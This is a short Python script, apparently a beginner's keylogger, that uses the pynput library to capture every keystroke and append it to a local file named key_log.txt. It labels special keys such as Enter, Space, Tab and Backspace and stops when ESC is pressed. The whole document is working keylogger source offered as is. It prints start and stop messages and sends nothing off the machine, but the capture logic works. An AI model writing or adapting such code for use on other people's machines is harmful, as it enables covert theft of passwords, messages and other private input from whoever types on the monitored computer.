from pynput import keyboard

# File where keystrokes will be saved
LOG_FILE = "key_log.txt"

def on_press(key):
    try:
        # Open log file in append mode
        with open(LOG_FILE, "a") as file:
            # If the key has a character representation, log it
            file.write(key.char)
    except AttributeError:
        # Handle special keys like Enter, Space, Backspace, etc.
        with open(LOG_FILE, "a") as file:
            if key == keyboard.Key.space:
                file.write(" [SPACE] ")
            elif key == keyboard.Key.enter:
                file.write("\n[ENTER]\n")
            elif key == keyboard.Key.tab:
                file.write(" [TAB] ")
            elif key == keyboard.Key.backspace:
                file.write(" [BACKSPACE] ")
            else:
                file.write(f" [{key}] ")

def on_release(key):
    # Stop logging if user presses ESC key
    if key == keyboard.Key.esc:
        print("Keylogger stopped!")
        return False

# Start listening to the keyboard
print("Keylogger started! Press ESC to stop.")
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
